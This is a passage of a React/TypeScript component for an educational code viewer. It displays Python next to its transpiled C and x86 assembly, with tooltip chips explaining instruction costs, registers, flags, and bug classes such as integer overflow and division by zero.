          {closedPanes.size > 0 && (
            <div style={{ display: 'flex', gap: 4, marginBottom: 6, flexShrink: 0, flexWrap: 'wrap' }}>
              {paneOrder.filter(p => closedPanes.has(p)).map(p => {
                const label: Record<string, string> = { python: 'PYTHON', c: 'C', asm: 'x86 ASM' }
                return (
                  <button
                    key={p}
                    onClick={() => openPane(p)}
                    style={{
                      fontSize: 10,
                      color: 'var(--cyan)',
                      border: '1px solid var(--cyan)44',
                      background: '#00ccff0d',
                      borderRadius: 2,
                      padding: '3px 10px',
                      letterSpacing: '0.1em',
                      fontFamily: 'Fira Code, monospace',
                      boxShadow: '0 0 4px #00ccff22',
                    }}
                  >
                    [+] {label[p] ?? p.toUpperCase()}
                  </button>
                )
              })}
            </div>
          )}

          {/* Panes row */}
          <div style={{ display: 'flex', flex: 1, overflow: 'hidden', gap: 6 }}>
            {(() => {
              const visible = paneOrder.filter(p => !closedPanes.has(p))
              return visible.map((pane, idx) => {
                const canLeft  = idx > 0
                const canRight = idx < visible.length - 1
                return (
                <div
                  key={pane}
                  onDragOver={e => handlePaneDragOver(pane, e)}
                  onDrop={e => handlePaneDrop(pane, e)}
                  onDragLeave={e => { if (!e.currentTarget.contains(e.relatedTarget as Node)) setDragOver(null) }}
                  onDragEnd={() => { dragSrc.current = null; setDragOver(null) }}
                  style={{
                    flex: 1,
                    minWidth: 0,
                    display: 'flex',
                    flexDirection: 'column',
                    borderRadius: 2,
                    outline: dragOver === pane ? '2px dashed #00ccff88' : '2px dashed transparent',
                    transition: 'outline-color 0.12s',
                  }}
                >
                  {/* Python editor */}
                  {pane === 'python' && (
                    <div style={{
                      display: 'flex',
                      flexDirection: 'column',
                      flex: 1,
                      background: 'var(--bg-panel)',
                      borderRadius: 2,
                      overflow: 'hidden',
                      border: activeVuln
                        ? `1px solid ${SEVERITY_COLOR[activeVuln.severity]}55`
                        : '1px solid var(--border-dim)',
                      boxShadow: activeVuln
                        ? `0 0 12px ${SEVERITY_COLOR[activeVuln.severity]}22`
                        : 'none',
                    }}>
                      <PaneHeader
                        title="PYTHON"
                        badge={activeVuln ? activeVuln.name : 'INPUT'}
                        badgeColor={activeVuln ? SEVERITY_COLOR[activeVuln.severity] : 'var(--green)'}
                        onClose={() => closePane('python')}
                        onDragStart={e => handlePaneDragStart('python', e)}
                        onMoveLeft={canLeft ? () => movePane('python', -1) : undefined}
                        onMoveRight={canRight ? () => movePane('python', 1) : undefined}
                      />
                      <div
                        style={{ flex: 1, overflow: 'auto', cursor: result ? 'pointer' : 'text' }}
                        onClick={handlePythonLineClick}
                      >
                        <CodeMirror
                          value={code}
                          onChange={handleCodeChange}
                          extensions={[python()]}
                          theme={oneDark}
                          style={{ height: '100%', fontSize: 13 }}
                          basicSetup={{ lineNumbers: true, foldGutter: false }}
                          onCreateEditor={(view) => { editorViewRef.current = view }}
                        />
                      </div>
                    </div>
                  )}

                  {/* C output — badge reflects the backend that produced it */}
                  {pane === 'c' && (result ? (
                    <CodePane
                      title="C"
                      badge={method === 'pyghidra' ? 'GHIDRA DECOMP' : 'TRANSPILED'}
                      lines={result.c_lines}
                      highlightMap={cHighlight}
                      activeLines={activeCLines}
                      onClose={() => closePane('c')}
                      onDragStart={e => handlePaneDragStart('c', e)}
                      onMoveLeft={canLeft ? () => movePane('c', -1) : undefined}
                      onMoveRight={canRight ? () => movePane('c', 1) : undefined}
                    />
                  ) : (
                    <PlaceholderPane
                      title="C"
                      badge={method === 'pyghidra' ? 'GHIDRA DECOMP' : 'TRANSPILED'}
                      onClose={() => closePane('c')}
                      onDragStart={e => handlePaneDragStart('c', e)}
                      onMoveLeft={canLeft ? () => movePane('c', -1) : undefined}
                      onMoveRight={canRight ? () => movePane('c', 1) : undefined}
                    />
                  ))}

                  {/* Assembly output */}
                  {pane === 'asm' && (result ? (
                    <AsmPane
                      title="x86 ASM"
                      badge={method === 'pyghidra' ? 'NUITKA + GHIDRA' : 'GCC -O0'}
                      lines={result.asm_lines}
                      highlightMap={asmHighlight}
                      activeLines={activeAsmLines}
                      infoMap={asmToInfo}
                      vuln={activeVuln ? {
                        name: activeVuln.name,
                        severity: activeVuln.severity,
                        explanation: activeVuln.explanation,
                        badPatterns: activeVuln.badAsm.patterns,
                        badDescription: activeVuln.badAsm.description,
                      } : null}
                      onClose={() => closePane('asm')}
                      onDragStart={e => handlePaneDragStart('asm', e)}
                      onMoveLeft={canLeft ? () => movePane('asm', -1) : undefined}
                      onMoveRight={canRight ? () => movePane('asm', 1) : undefined}
                    />
                  ) : (
                    <PlaceholderPane
                      title="x86 ASM"
                      badge={method === 'pyghidra' ? 'NUITKA + GHIDRA' : 'GCC -O0'}
                      onClose={() => closePane('asm')}
                      onDragStart={e => handlePaneDragStart('asm', e)}
                      onMoveLeft={canLeft ? () => movePane('asm', -1) : undefined}
                      onMoveRight={canRight ? () => movePane('asm', 1) : undefined}
                    />
                  ))}
                </div>
              )})
            })()}
          </div>
        </div>
      </div>

      {/* ── Legend / status bar ── */}
      {result && (
        <div style={{
          display: 'flex',
          flexWrap: 'wrap',
          alignItems: 'center',
          gap: 4,
          padding: '5px 10px',
          background: 'var(--bg-header)',
          borderTop: '1px solid var(--border-mid)',
          minHeight: 34,
          flexShrink: 0,
        }}>
          <span style={{
            fontSize: 9,
            color: 'var(--text-dim)',
            letterSpacing: '0.12em',
            marginRight: 6,
            whiteSpace: 'nowrap',
          }}>
            TRACE::
          </span>
          {result.cost_summary && (
            <span
              title="Total x86 instructions emitted by this program. Higher = more work at the CPU level."
              style={{
                fontSize: 9,
                fontWeight: 700,
                color: 'var(--cyan)',
                background: 'var(--cyan-dim)',
                border: '1px solid var(--cyan)',
                borderRadius: 2,
                padding: '0 6px',
                letterSpacing: '0.08em',
                marginRight: 6,
                whiteSpace: 'nowrap',
                fontFamily: 'Fira Code, monospace',
              }}
            >
              COST:: {result.cost_summary.total_instructions} INSTR
            </span>
          )}
          {result.cost_summary?.category_totals && formatMix(result.cost_summary.category_totals) && (
            <span
              title={`Instruction mix — how the program's x86 splits across categories: ${formatMix(result.cost_summary.category_totals)}. At -O0, a high 'memory' share reflects stack spilling.`}
              style={{
                fontSize: 9,
                fontWeight: 700,
                color: 'var(--text-muted)',
                border: '1px solid var(--border-mid)',
                borderRadius: 2,
                padding: '0 6px',
                letterSpacing: '0.08em',
                marginRight: 6,
                whiteSpace: 'nowrap',
                fontFamily: 'Fira Code, monospace',
              }}
            >
              MIX:: {formatMix(result.cost_summary.category_totals)}
            </span>
          )}
          {result.register_summary?.register_totals && formatRegisterTotals(result.register_summary.register_totals) && (
            <span
              title={`Register footprint — how many instructions touch each x86 register: ${formatRegisterTotals(result.register_summary.register_totals)}. Integer division implicitly uses the %edx:%eax pair, so %edx can appear even when your code never names it.`}
              style={{
                fontSize: 9,
                fontWeight: 700,
                color: 'var(--text-muted)',
                border: '1px solid var(--border-mid)',
                borderRadius: 2,
                padding: '0 6px',
                letterSpacing: '0.08em',
                marginRight: 6,
                whiteSpace: 'nowrap',
                fontFamily: 'Fira Code, monospace',
                cursor: 'help',
              }}
            >
              REGS:: {formatRegisterTotals(result.register_summary.register_totals)}
            </span>
          )}
          {result.memory_summary?.memory_totals && formatMemory(result.memory_summary.memory_totals) && (
            <span
              title={`Memory traffic — total memory reads (loads) and writes (stores): ${formatMemory(result.memory_summary.memory_totals)}. At -O0 every variable lives on the stack, so even 'x += 1' is a load → compute → store round-trip. High load/store counts are pure stack shuffling an optimising build would keep in registers instead.`}
              style={{
                fontSize: 9,
                fontWeight: 700,
                color: 'var(--text-muted)',
                border: '1px solid var(--border-mid)',
                borderRadius: 2,
                padding: '0 6px',
                letterSpacing: '0.08em',
                marginRight: 6,
                whiteSpace: 'nowrap',
                fontFamily: 'Fira Code, monospace',
                cursor: 'help',
              }}
            >
              MEM:: {formatMemory(result.memory_summary.memory_totals)}
            </span>
          )}
          {result.branch_sense_summary?.branch_totals && formatBranchSenses(result.branch_sense_summary.branch_totals) && (
            <span
              title={`Branch map — conditional jumps by sense: ${formatBranchSenses(result.branch_sense_summary.branch_totals)}. x86 has parallel SIGNED (jl/jle/jg/jge) and UNSIGNED (jb/jbe/ja/jae) jumps that test the same compare. This transpiler emits all-int C, so gcc emits SIGNED branches — an UNSIGNED branch here would mean a comparison was treated as unsigned, the classic bug that lets a negative length slip past a bounds check.`}
              style={{
                fontSize: 9,
                fontWeight: 700,
                color: 'var(--text-muted)',
                border: '1px solid var(--border-mid)',
                borderRadius: 2,
                padding: '0 6px',
                letterSpacing: '0.08em',
                marginRight: 6,
                whiteSpace: 'nowrap',
                fontFamily: 'Fira Code, monospace',
                cursor: 'help',
              }}
            >
              SENSE:: {formatBranchSenses(result.branch_sense_summary.branch_totals)}
            </span>
          )}
          {result.addressing_summary?.addressing_totals && formatAddressing(result.addressing_summary.addressing_totals) && (
            <span
              title={`Addressing modes — how the program's asm operands form their addresses: ${formatAddressing(result.addressing_summary.addressing_totals)}. imm = immediate constant ($5), reg = register-direct (%eax), disp = base+displacement (a stack local, -4(%ebp)), idx = scaled base+index (an array element, (%ebp,%eax,4)), seg = segment-relative (the stack canary, %gs:20), direct = a bare symbol / code target. At -O0 'disp' dominates because every local is spilled to the stack; an 'idx' operand is the fingerprint of array access — 'xs[i]' becomes exactly that mode, and an idx read with no nearby bounds check is how out-of-range array reads hide in a disassembly; a 'seg' operand is gcc's stack protector (-fstack-protector-strong) made visible.`}
              style={{
                fontSize: 9,
                fontWeight: 700,
                color: 'var(--text-muted)',
                border: '1px solid var(--border-mid)',
                borderRadius: 2,
                padding: '0 6px',
                letterSpacing: '0.08em',
                marginRight: 6,
                whiteSpace: 'nowrap',
                fontFamily: 'Fira Code, monospace',
                cursor: 'help',
              }}
            >
              ADDR:: {formatAddressing(result.addressing_summary.addressing_totals)}
            </span>
          )}
          {result.flag_summary?.flag_totals && formatFlagEffects(result.flag_summary.flag_totals) && (
            <span
              title={`EFLAGS map — how the program's instructions split by their flag role: ${formatFlagEffects(result.flag_summary.flag_totals)}. cmp = a dedicated cmp/test flag setter; alu = arithmetic (add/sub/and/shift/...) that sets flags as a side effect; use = a flag consumer (a conditional jump / setcc / cmov). x86 conditional control flow rides on EFLAGS, which appears in NO operand: a 'jge' reads flags a prior 'cmpl' set, with nothing in the jump's text naming the comparison. Reading backward from a jump to the instruction that set its flags is a core reverse-engineering skill. In a healthy program 'cmp' tracks 'use' (each jump has its compare); an 'alu' instruction landing between a compare and its jump would silently clobber the flags the branch depends on — the hazard this map trains the eye to see.`}
              style={{
                fontSize: 9,
                fontWeight: 700,
                color: 'var(--text-muted)',
                border: '1px solid var(--border-mid)',
                borderRadius: 2,
                padding: '0 6px',
                letterSpacing: '0.08em',
                marginRight: 6,
                whiteSpace: 'nowrap',
                fontFamily: 'Fira Code, monospace',
                cursor: 'help',
              }}
            >
              EFLAGS:: {formatFlagEffects(result.flag_summary.flag_totals)}
            </span>
          )}
          {result.cycle_summary && result.cycle_summary.total_cycles > 0 && (
            <span
              title={`Cycle-cost estimate — a latency-weighted sharpening of the raw instruction count. Each instruction carries an approximate relative cost (integer divide ≈20, multiply/call ≈3-4, most staples 1); this is their sum across the program. Compare it with COST:: — the gap shows how much apparent work is a few genuinely expensive operations versus many cheap ones. The costliest Python line is not always the one with the most instructions. NOTE: coarse relative teaching estimates, not cycle-accurate figures.`}
              style={{
                fontSize: 9,
                fontWeight: 700,
                color: 'var(--text-muted)',
                border: '1px solid var(--border-mid)',
                borderRadius: 2,
                padding: '0 6px',
                letterSpacing: '0.08em',
                marginRight: 6,
                whiteSpace: 'nowrap',
                fontFamily: 'Fira Code, monospace',
                cursor: 'help',
              }}
            >
              CYCLES:: {formatCycles(result.cycle_summary.total_cycles)}
            </span>
          )}
          {result.asm_glossary && result.asm_glossary.length > 0 && (
            <span
              title={`Instruction glossary — what each distinct x86 mnemonic in the ASM pane means:\n\n${formatGlossary(result.asm_glossary)}`}
              style={{
                fontSize: 9,
                fontWeight: 700,
                color: 'var(--text-muted)',
                border: '1px solid var(--border-mid)',
                borderRadius: 2,
                padding: '0 6px',
                letterSpacing: '0.08em',
                marginRight: 6,
                whiteSpace: 'nowrap',
                fontFamily: 'Fira Code, monospace',
                cursor: 'help',
              }}
            >
              GLOSSARY:: {result.asm_glossary.length} OPS
            </span>
          )}
          {result.strength_summary?.hint_totals && formatHintTotals(result.strength_summary.hint_totals) && (
            <span
              title={`Strength hints — arithmetic the compiler rewrites vs. what it can't: ${formatHintTotals(result.strength_summary.hint_totals)}. Even at -O0 a power-of-two multiply/divide is strength-reduced to a shift (or a bitwise AND for %), so no imul/idiv appears; only a divide by a runtime value stays a real, costly idiv. Click a flagged line below to see which.`}
              style={{
                fontSize: 9,
                fontWeight: 700,
                color: 'var(--text-muted)',
                border: '1px solid var(--border-mid)',
                borderRadius: 2,
                padding: '0 6px',
                letterSpacing: '0.08em',
                marginRight: 6,
                whiteSpace: 'nowrap',
                fontFamily: 'Fira Code, monospace',
                cursor: 'help',
              }}
            >
              HINTS:: {result.strength_summary.hints.length}
            </span>
          )}
          {result.overflow_summary?.risk_totals && formatOverflowTotals(result.overflow_summary.risk_totals) && (
            <span
              title={`Integer-overflow risks — multiplication that can silently wrap the 32-bit C int the transpiler emits: ${formatOverflowTotals(result.overflow_summary.risk_totals)}. Python ints are arbitrary precision, but the emitted C int is 32-bit signed (INT_MAX 2,147,483,647); a product above that wraps with no error (CWE-190). Click a flagged line below to see the imul it becomes.`}
              style={{
                fontSize: 9,
                fontWeight: 700,
                color: 'var(--text-muted)',
                border: '1px solid var(--border-mid)',
                borderRadius: 2,
                padding: '0 6px',
                letterSpacing: '0.08em',
                marginRight: 6,
                whiteSpace: 'nowrap',
                fontFamily: 'Fira Code, monospace',
                cursor: 'help',
              }}
            >
              OVERFLOW:: {result.overflow_summary.risks.length}
            </span>
          )}
          {result.divzero_summary?.risk_totals && formatDivZeroTotals(result.divzero_summary.risk_totals) && (
            <span
              title={`Division-by-zero risks — a divide/remainder that lowers to a single idiv which faults on a zero divisor: ${formatDivZeroTotals(result.divzero_summary.risk_totals)}. Python's // and % raise a catchable ZeroDivisionError, but the emitted C int divide is an idiv, and idiv by zero is a CPU divide-error (#DE) the kernel turns into SIGFPE — the process crashes with nothing to catch (CWE-369, a one-instruction denial of service). Click a flagged line below to see the idiv it becomes.`}
              style={{
                fontSize: 9,
                fontWeight: 700,
                color: 'var(--text-muted)',
                border: '1px solid var(--border-mid)',
                borderRadius: 2,
                padding: '0 6px',
                letterSpacing: '0.08em',
                marginRight: 6,
                whiteSpace: 'nowrap',
                fontFamily: 'Fira Code, monospace',
                cursor: 'help',
              }}
            >
              DIV0:: {result.divzero_summary.risks.length}
            </span>
          )}
          {result.signed_divmod_summary?.risk_totals && formatSignedDivModTotals(result.signed_divmod_summary.risk_totals) && (
            <span
              title={`Signed //,% divergences — a floor-divide or modulo on a runtime operand whose result silently differs from the C int division the transpiler emits: ${formatSignedDivModTotals(result.signed_divmod_summary.risk_totals)}. Python's // floors toward −∞ but the emitted idiv (or the sar+sign-fix gcc uses for a power-of-two divisor) truncates toward zero, and Python's % follows the divisor's sign while C's follows the dividend's. They agree for non-negative operands but DIVERGE for negatives — e.g. -7 // 2 is -4 in Python but -3 here, and -7 % 3 is 2 in Python but -1 here — a wrong answer with no error raised (unlike the catchable ZeroDivisionError the DIV0 chip covers). Click a flagged line below to see the idiv it becomes.`}
              style={{
                fontSize: 9,
                fontWeight: 700,
                color: 'var(--text-muted)',
                border: '1px solid var(--border-mid)',
                borderRadius: 2,
                padding: '0 6px',
                letterSpacing: '0.08em',
                marginRight: 6,
                whiteSpace: 'nowrap',
                fontFamily: 'Fira Code, monospace',
                cursor: 'help',
              }}
            >
              SIGNDIV:: {result.signed_divmod_summary.risks.length}
            </span>
          )}
          {result.construct_summary?.construct_totals && formatConstructTotals(result.construct_summary.construct_totals) && (
            <span
              title={`Construct map — the kind of Python statement on each mapped line: ${formatConstructTotals(result.construct_summary.construct_totals)}. Each construct lowers to a recognisable asm shape, so naming it points the eye straight at that shape in the ASM pane: a 'for' becomes a BACKWARD conditional jump (the loop back-edge), an 'if'/'elif' a FORWARD jump around its body (the branch-around), a 'def' a prologue/epilogue (push %ebp … leave; ret), a 'return' loads %eax then returns, a 'break' is an unconditional jump out of the loop. Reading those shapes off a disassembly — loop = backward branch, if/else = forward-around — is a day-one reverse-engineering skill; this chip is the Python-keyword→asm-shape key. Hover a line below for its own shape hint.`}
              style={{
                fontSize: 9,
                fontWeight: 700,
                color: 'var(--text-muted)',
                border: '1px solid var(--border-mid)',
                borderRadius: 2,
                padding: '0 6px',
                letterSpacing: '0.08em',
                marginRight: 6,
                whiteSpace: 'nowrap',
                fontFamily: 'Fira Code, monospace',
                cursor: 'help',
              }}
            >
              FORM:: {formatConstructTotals(result.construct_summary.construct_totals)}
            </span>
          )}
          {result.python_lines.map((line, i) => {
            const pyLine = i + 1
            const mapping = result.line_map[pyLine] as LineMapping | undefined
            if (!mapping) return null
            const isActive = activePyLine === pyLine
            const flags = mapping.flags ?? []
            const count = mapping.asm_count ?? 0
            const flagTitle = flags.length
              ? ` — expensive: ${flags.map(f => FLAG_LABEL[f] ?? f).join(', ')}`
              : ''
            const mixTitle = formatMix(mapping.category_counts)
              ? ` — mix: ${formatMix(mapping.category_counts)}`
              : ''
            const regs = mapping.registers ?? []
            const regsTitle = regs.length
              ? ` — regs: ${regs.map(r => `%${r}`).join(', ')}`
              : ''
            const memTitle = formatMemory(mapping.memory_counts)
              ? ` — mem: ${formatMemory(mapping.memory_counts)}`
              : ''
            const hints = mapping.strength_hints ?? []
            const hintTitle = hints.length
              ? `\n${hints.map(h => `⚡ ${HINT_LABEL[h.kind] ?? h.kind}: ${h.message}`).join('\n')}`
              : ''
            const overflow = mapping.overflow_hints ?? []
            const overflowTitle = overflow.length
              ? `\n${overflow.map(o => `∞ ${OVERFLOW_LABEL[o.kind] ?? o.kind}: ${o.message}`).join('\n')}`
              : ''
            const divzero = mapping.divzero_hints ?? []
            const divzeroTitle = divzero.length
              ? `\n${divzero.map(d => `⊘ ${DIVZERO_LABEL[d.kind] ?? d.kind}: ${d.message}`).join('\n')}`
              : ''
            const signedDivMod = mapping.signed_divmod_hints ?? []
            const signedDivModTitle = signedDivMod.length
              ? `\n${signedDivMod.map(s => `${SIGNED_DIVMOD_MARKER[s.kind] ?? '⌊⌋'} ${SIGNED_DIVMOD_LABEL[s.kind] ?? s.kind}: ${s.message}`).join('\n')}`
              : ''
            const branchTitle = formatBranchSenses(mapping.branch_sense_counts)
              ? ` — branch: ${formatBranchSenses(mapping.branch_sense_counts)}`
              : ''
            const cycTitle = formatCycles(mapping.cycle_estimate)
              ? ` — cost: ${formatCycles(mapping.cycle_estimate)}`
              : ''
            const addrTitle = formatAddressing(mapping.addressing_counts)
              ? ` — addr: ${formatAddressing(mapping.addressing_counts)}`
              : ''
            const eflagsTitle = formatFlagEffects(mapping.flag_effect_counts)
              ? ` — eflags: ${formatFlagEffects(mapping.flag_effect_counts)}`
              : ''
            const formTitle = mapping.construct_kind
              ? ` — form: ${CONSTRUCT_LABEL[mapping.construct_kind] ?? mapping.construct_kind}${CONSTRUCT_ASM_HINT[mapping.construct_kind] ? ` (${CONSTRUCT_ASM_HINT[mapping.construct_kind]})` : ''}`
              : ''
            return (
              <button
                key={pyLine}
                onClick={() => setActivePyLine(isActive ? null : pyLine)}
                style={{
                  background: isActive ? `${mapping.color}22` : 'transparent',
                  color: isActive ? mapping.color : `${mapping.color}99`,
                  border: `1px solid ${isActive ? mapping.color : `${mapping.color}44`}`,
                  borderRadius: 2,
                  padding: '1px 8px',
                  fontSize: 10,
                  fontFamily: 'Fira Code, monospace',
                  maxWidth: 220,
                  overflow: 'hidden',
                  textOverflow: 'ellipsis',
                  whiteSpace: 'nowrap',
                  letterSpacing: '0.04em',
                  boxShadow: isActive ? `0 0 6px ${mapping.color}55` : 'none',
                  transition: 'all 0.1s',
                }}
                title={`Line ${pyLine}: ${line} — ${count} asm instr${formTitle}${cycTitle}${mixTitle}${regsTitle}${memTitle}${addrTitle}${eflagsTitle}${branchTitle}${flagTitle}${hintTitle}${overflowTitle}${divzeroTitle}${signedDivModTitle}`}
              >
                L{pyLine}: {line.trim().slice(0, 24)}{line.trim().length > 24 ? '…' : ''}
                {count > 0 && (
                  <span style={{ color: 'var(--text-muted)', marginLeft: 5 }}>·{count}</span>
                )}
                {flags.map(f => (
                  <span
                    key={f}
                    style={{ color: 'var(--red)', marginLeft: 3, fontWeight: 700 }}
                  >
                    {FLAG_MARKER[f] ?? '!'}
                  </span>
                ))}
                {hints.map(h => (
                  <span
                    key={h.kind}
                    style={{ color: 'var(--cyan)', marginLeft: 3, fontWeight: 700 }}
                  >
                    {HINT_MARKER[h.kind] ?? '⚡'}
                  </span>
                ))}
                {overflow.map(o => (
                  <span
                    key={o.kind}
                    style={{ color: 'var(--red)', marginLeft: 3, fontWeight: 700 }}
                    title={OVERFLOW_LABEL[o.kind] ?? o.kind}
                  >
                    {OVERFLOW_MARKER[o.kind] ?? '∞'}
                  </span>
                ))}
                {divzero.map(d => (
                  <span
                    key={d.kind}
                    style={{ color: 'var(--red)', marginLeft: 3, fontWeight: 700 }}
                    title={DIVZERO_LABEL[d.kind] ?? d.kind}
                  >
                    {DIVZERO_MARKER[d.kind] ?? '⊘'}
                  </span>
                ))}
                {signedDivMod.map(s => (
                  <span
                    key={s.kind}
                    style={{ color: 'var(--green)', marginLeft: 3, fontWeight: 700 }}
                    title={SIGNED_DIVMOD_LABEL[s.kind] ?? s.kind}
                  >
                    {SIGNED_DIVMOD_MARKER[s.kind] ?? '⌊⌋'}
                  </span>
                ))}
              </button>
            )
          })}
        </div>
      )}
    </div>
  )
}

// ─── Shared sub-components ─────────────────────────────────────────────────

function PaneHeader({
  title, badge, badgeColor, onClose, onDragStart, onMoveLeft, onMoveRight,
}: {
  title: string; badge?: string; badgeColor?: string;
  onClose?: () => void; onDragStart?: (e: React.DragEvent) => void;
  onMoveLeft?: () => void; onMoveRight?: () => void;
}) {
  return (
    <div style={{
      padding: '7px 10px',
      background: 'var(--bg-header)',
      borderBottom: '1px solid var(--border-dim)',
      display: 'flex',
      alignItems: 'center',
      gap: 6,
      flexShrink: 0,
    }}>
      <span
        draggable={!!onDragStart}
        onDragStart={onDragStart}
        title="Drag to reorder"
        style={{
          cursor: onDragStart ? 'grab' : 'default',
          color: 'var(--border-bright)',
          fontSize: 13,
          userSelect: 'none',
          flexShrink: 0,
          letterSpacing: '-1px',
        }}
      >⠿</span>
      <span style={{
        fontWeight: 700,
        fontSize: 11,
        color: 'var(--text-dim)',
        textTransform: 'uppercase',
        letterSpacing: '0.14em',
        fontFamily: 'Fira Code, monospace',
      }}>
        &gt;_ {title}
      </span>
      {badge && (
        <span style={{
          background: `${badgeColor ?? 'var(--cyan)'}18`,
          color: badgeColor ?? 'var(--cyan)',
          border: `1px solid ${badgeColor ?? 'var(--cyan)'}44`,
          borderRadius: 2,
          padding: '0 6px',
          fontSize: 9,
          fontWeight: 700,
          letterSpacing: '0.1em',
          fontFamily: 'Fira Code, monospace',
        }}>
          {badge}
        </span>
      )}
      <span style={{ flex: 1 }} />
      {onMoveLeft && (
        <button onClick={onMoveLeft} title="Move pane left" style={CTRL_BTN_STYLE}>◀</button>
      )}
      {onMoveRight && (
        <button onClick={onMoveRight} title="Move pane right" style={CTRL_BTN_STYLE}>▶</button>
      )}
      {onClose && (
        <button onClick={onClose} title="Close pane" style={CTRL_BTN_STYLE}>×</button>
      )}
    </div>
  )
}

const CTRL_BTN_STYLE: React.CSSProperties = {
  padding: '1px 5px',
  fontSize: 10,
  color: 'var(--text-muted)',
  border: '1px solid var(--border-dim)',
  borderRadius: 2,
  lineHeight: 1,
  flexShrink: 0,
}

function PlaceholderPane({
  title, badge, onClose, onDragStart, onMoveLeft, onMoveRight,
}: {
  title: string; badge?: string;
  onClose?: () => void; onDragStart?: (e: React.DragEvent) => void;
  onMoveLeft?: () => void; onMoveRight?: () => void;
}) {
  return (
    <div style={{
      flex: 1,
      minWidth: 0,
      background: 'var(--bg-panel)',
      borderRadius: 2,
      border: '1px solid var(--border-dim)',
      display: 'flex',
      flexDirection: 'column',
    }}>
      <PaneHeader title={title} badge={badge} onClose={onClose} onDragStart={onDragStart} onMoveLeft={onMoveLeft} onMoveRight={onMoveRight} />
      <div style={{
        flex: 1,
        display: 'flex',
        flexDirection: 'column',
        alignItems: 'center',
        justifyContent: 'center',
        gap: 8,
        color: 'var(--text-muted)',
        fontFamily: 'Fira Code, monospace',
        fontSize: 12,
      }}>
        <pre style={{ color: 'var(--border-bright)', lineHeight: '1.4', fontSize: 11, margin: 0 }}>{
`┌─────────────────┐
│  AWAITING INPUT │
└─────────────────┘`
        }</pre>
        <span style={{ fontSize: 10, letterSpacing: '0.1em', color: 'var(--text-dim)' }}>
          PRESS <span style={{ color: 'var(--green)' }}>[&gt; COMPILE]</span> TO BEGIN
        </span>
        <span className="cursor-blink" style={{ color: 'var(--green)', fontSize: 16 }}>█</span>
      </div>
    </div>
  )
}